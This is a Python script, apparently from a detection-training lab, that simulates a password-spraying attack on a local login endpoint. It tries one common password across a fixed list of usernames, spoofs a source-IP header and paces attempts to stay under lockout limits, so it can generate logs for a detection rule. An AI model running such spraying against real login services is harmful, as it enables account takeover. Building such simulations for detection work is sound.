"""Simulate a password-spraying attack: one common password tried against many accounts.

Each account sees only one failed login, which stays under per-account lockout
limits. That is what makes spraying effective against real systems, and why it
needs its own detection rule.
"""

import argparse
import json
import time
import urllib.error
import urllib.request

USERNAMES = ["admin", "jsmith", "mlee", "agarcia", "bwilson", "kchen", "dpatel", "support"]


def try_login(target, ip, username, password):
    body = json.dumps({"username": username, "password": password}).encode()
    request = urllib.request.Request(
        f"{target}/login",
        data=body,
        headers={"Content-Type": "application/json", "X-Source-IP": ip},
        method="POST",
    )
    try:
        with urllib.request.urlopen(request, timeout=5) as response:
            return response.status
    except urllib.error.HTTPError as error:
        return error.code  # 401 means the login failed, which is what we want


def main():
    parser = argparse.ArgumentParser(description="Simulate a password-spraying attack")
    parser.add_argument("--target", default="http://127.0.0.1:9000")
    parser.add_argument("--ip", default="10.0.0.77", help="pretend attacker address")
    parser.add_argument("--password", default="Winter2026!", help="the one password tried everywhere")
    parser.add_argument("--delay", type=float, default=0.5, help="seconds between attempts")
    args = parser.parse_args()

    print(f"Trying password '{args.password}' against {len(USERNAMES)} accounts from {args.ip}...")
    for username in USERNAMES:
        status = try_login(args.target, args.ip, username, args.password)
        print(f"  {username}: HTTP {status}")
        time.sleep(args.delay)
    print("Done. Failed logins were written to env/logs/auth.log.")


if __name__ == "__main__":
    main()
